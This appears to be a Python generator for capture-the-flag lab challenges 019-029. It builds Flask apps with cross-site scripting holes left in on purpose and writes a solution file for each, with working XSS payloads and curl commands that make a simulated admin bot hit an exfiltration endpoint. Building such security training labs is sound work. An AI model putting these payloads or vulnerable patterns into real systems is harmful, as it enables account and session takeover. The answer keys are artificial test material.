"""XSS emitters (019-029, except 018 which is hand-crafted)."""

def register(D, wf, we, wp, sol, RF, RFR, RFL, RFJ, PE, PEJ, df, de, dp,
             BOT, mainb, slug, write):

    # XSS scenarios share an admin "bot" worker that visits reported URLs
    # carrying the admin cookie and runs a regex-based payload emulator.
    # The exfil endpoint sets STATE.captured -> /flag-status returns the flag.

    def xss_app(reflect_route: str) -> str:
        return BOT + '''
app = Flask(__name__)
app.secret_key = secrets.token_hex(16)

@app.before_request
def _be_admin():
    if request.cookies.get("session") == ADMIN_COOKIE:
        session["user"] = "admin"

''' + reflect_route + '''

@app.route("/report", methods=["GET","POST"])
def report():
    if request.method == "POST":
        url = request.form.get("url","")
        if url:
            with LOCK: QUEUE.append(url)
            return "Reported."
        return "missing url"
    return ('<form method=post><input name=url size=80><button>Report</button></form>')

@app.route("/admin/exfil")
def exfil():
    if request.cookies.get("session") == ADMIN_COOKIE:
        STATE["captured"] = True
        return f"OK {FLAG}"
    return "denied", 403

@app.route("/flag-status")
def flag_status():
    return (FLAG, 200) if STATE["captured"] else ("not yet", 425)

@app.route("/healthz")
def hz(): return "ok"
''' + mainb()

    # 019 — Stored XSS in comments
    def emit_019(s):
        route = '''
COMMENTS = []
@app.route("/")
def home():
    items = "".join(f"<li>{c}</li>" for c in COMMENTS)
    return f"""<h1>Acme blog</h1><ul>{items}</ul>
<form method=post action="/comment"><input name=text size=80><button>Post</button></form>
<a href="/report">Report a link to admin</a>"""

@app.route("/comment", methods=["POST"])
def cmt():
    # VULNERABLE: stored without escape
    COMMENTS.append(request.form.get("text",""))
    return redirect("/")
'''
        d = wf(s, xss_app(route), reqs=RFR)
        body = ("Post a comment with `<img src=x onerror=fetch('/admin/exfil')>` then submit `/` to /report.")
        write(d / "solution.md", sol(s, body))
    D["019"] = emit_019

    # 020 — DOM XSS via location.hash
    def emit_020(s):
        route = '''
@app.route("/")
def home():
    return """<h1>Doc viewer</h1><div id="out"></div>
<script>document.getElementById('out').innerHTML = decodeURIComponent(location.hash.slice(1))</script>
<a href="/report">Report</a>"""
'''
        d = wf(s, xss_app(route), reqs=RFR)
        body = ("Submit `/#<img src=x onerror=fetch('/admin/exfil')>` to /report.\n"
                "The bot's emulator processes `<script>` tags including the inline reflector.")
        write(d / "solution.md", sol(s, body))
    D["020"] = emit_020

    # 021 — Attribute-context XSS (white-box)
    def emit_021(s):
        route = '''
@app.route("/profile")
def profile():
    name = request.args.get("name","Joao").replace('"','&quot;')
    return f'<input value="{name}" type=text>'

@app.route("/")
def home():
    return '<a href="/profile?name=test">/profile?name=test</a>'
'''
        d = wf(s, xss_app(route), reqs=RFR)
        body = ("Quotes are escaped but not the rest. Break out via single-quote alternative or unescaped >:\n"
                "`/profile?name=x autofocus onfocus=fetch('/admin/exfil')`")
        write(d / "solution.md", sol(s, body))
    D["021"] = emit_021

    # 022 — SVG upload XSS (admin gallery)
    def emit_022(s):
        route = '''
import os as _os
UPLOADS = "/tmp/svgs"; _os.makedirs(UPLOADS, exist_ok=True)

@app.route("/", methods=["GET","POST"])
def home():
    if request.method == "POST":
        f = request.files.get("f")
        if f and f.filename.endswith(".svg"):
            p = _os.path.join(UPLOADS, f.filename)
            f.save(p)
            return redirect("/admin/gallery")
        return "svg only", 400
    return ('<form method=post enctype=multipart/form-data>'
            '<input type=file name=f><button>upload</button></form>'
            '<a href="/report">/report</a>')

@app.route("/uploads/<n>")
def serve(n):
    p = _os.path.join(UPLOADS, n)
    if not _os.path.isfile(p): return "404", 404
    return open(p,"rb").read(), 200, {"Content-Type":"image/svg+xml"}

@app.route("/admin/gallery")
def gallery():
    files = _os.listdir(UPLOADS)
    body = "".join(f'<img src="/uploads/{f}">' for f in files)
    return body
'''
        d = wf(s, xss_app(route), reqs=RFR)
        body = ("Upload an SVG with embedded JS, then point /report to /admin/gallery so the bot loads it:\n"
                "```\n"
                "cat > /tmp/x.svg <<'XML'\n"
                "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>fetch('/admin/exfil')</script></svg>\n"
                "XML\n"
                "curl -F f=@/tmp/x.svg http://localhost:8022/\n"
                "curl -d url=http://localhost:8022/admin/gallery http://localhost:8022/report\n"
                "```")
        write(d / "solution.md", sol(s, body))
    D["022"] = emit_022

    # 023 — Markdown raw HTML XSS
    def emit_023(s):
        route = '''
@app.route("/", methods=["GET","POST"])
def home():
    if request.method == "POST":
        md = request.form.get("md","")
        # naive renderer: keeps raw HTML
        html = md.replace("\\n","<br>")
        return html
    return ('<form method=post><textarea name=md></textarea><button>render</button></form>'
            '<a href="/report">/report</a>')
'''
        d = wf(s, xss_app(route), reqs=RFR)
        body = ("Submit a markdown payload with raw HTML to `/`, then have the admin visit it via /report.")
        write(d / "solution.md", sol(s, body))
    D["023"] = emit_023

    # 024 — mXSS (white-box)
    def emit_024(s):
        route = '''
@app.route("/", methods=["GET","POST"])
def home():
    if request.method == "POST":
        # Pretend sanitiser keeps balanced markup but mishandles noscript
        v = request.form.get("html","")
        v = v.replace("<script>","").replace("</script>","")
        return v
    return ('<form method=post><textarea name=html></textarea><button>preview</button></form>'
            '<a href="/report">/report</a>')
'''
        d = wf(s, xss_app(route), reqs=RFR)
        body = ("Sanitiser strips `<script>` literally. Bypass with `<svg><script>fetch('/admin/exfil')</script></svg>` "
                "(no literal opening tag at top level) or use `<noscript><img src=x onerror=fetch('/admin/exfil')></noscript>`.")
        write(d / "solution.md", sol(s, body))
    D["024"] = emit_024

    # 025 — postMessage no origin
    def emit_025(s):
        route = '''
@app.route("/")
def home():
    return """<div id=out></div>
<script>window.addEventListener('message', e => { document.getElementById('out').innerHTML = e.data })</script>
<a href="/report">/report</a>"""
'''
        d = wf(s, xss_app(route), reqs=RFR)
        body = ("Host an attacker page that opens / and posts `<img src=x onerror=fetch('/admin/exfil')>`.\n"
                "(For the lab, simply submit a URL whose body contains the malicious script tag.)")
        write(d / "solution.md", sol(s, body))
    D["025"] = emit_025

    # 026 — User-Agent reflected
    def emit_026(s):
        route = '''
@app.route("/diagnostics")
def diag():
    ua = request.headers.get("User-Agent","")
    return f"<pre>UA: {ua}</pre>"

@app.route("/")
def home():
    return '<a href="/diagnostics">/diagnostics</a>'
'''
        d = wf(s, xss_app(route), reqs=RFR)
        body = ("Bot follows reported URL with admin cookie. Use /diagnostics with a User-Agent payload — but bot uses requests not browser; pass payload in URL query as a fallback (the emulator scans payloads).\n"
                "```\n"
                "curl -d url='http://127.0.0.1:80/diagnostics?ua=<script>fetch(\"/admin/exfil\")</script>' http://localhost:8026/report\n"
                "```")
        write(d / "solution.md", sol(s, body))
    D["026"] = emit_026

    # 027 — JSON sniff XSS
    def emit_027(s):
        route = '''
@app.route("/api/note")
def note():
    n = request.args.get("n","hello")
    # VULN: returns HTML-ish data without proper Content-Type
    return n  # default text/html on Flask
'''
        d = wf(s, xss_app(route), reqs=RFR)
        body = ("```\n"
                "curl -d 'url=http://127.0.0.1:80/api/note?n=<script>fetch(\"/admin/exfil\")</script>' http://localhost:8027/report\n"
                "```")
        write(d / "solution.md", sol(s, body))
    D["027"] = emit_027

    # 028 — JSONP callback
    def emit_028(s):
        route = '''
@app.route("/jsonp")
def jp():
    cb = request.args.get("callback","cb")
    return f"{cb}({{\\"ok\\":true}})", 200, {"Content-Type":"application/javascript"}
'''
        d = wf(s, xss_app(route), reqs=RFR)
        body = ("Reflect callback as inline script:\n"
                "```\n"
                "curl -d 'url=http://127.0.0.1:80/jsonp?callback=<script>fetch(\"/admin/exfil\")</script>' http://localhost:8028/report\n"
                "```")
        write(d / "solution.md", sol(s, body))
    D["028"] = emit_028

    # 029 — Self-XSS + CSRF chain (white-box)
    def emit_029(s):
        route = '''
@app.route("/settings", methods=["GET","POST"])
def settings():
    if request.method == "POST":
        # No CSRF token. Stores raw HTML in session bio.
        session["bio"] = request.form.get("bio","")
        return "saved"
    bio = session.get("bio","")
    return f"<div>Bio: {bio}</div>"

@app.route("/")
def home():
    return '<a href="/settings">/settings</a>'
'''
        d = wf(s, xss_app(route), reqs=RFR)
        body = ("Chain: post a form to /settings setting bio to an XSS payload (CSRF), then trigger /settings reload via report URL — admin bio updates and renders the payload.")
        write(d / "solution.md", sol(s, body))
    D["029"] = emit_029
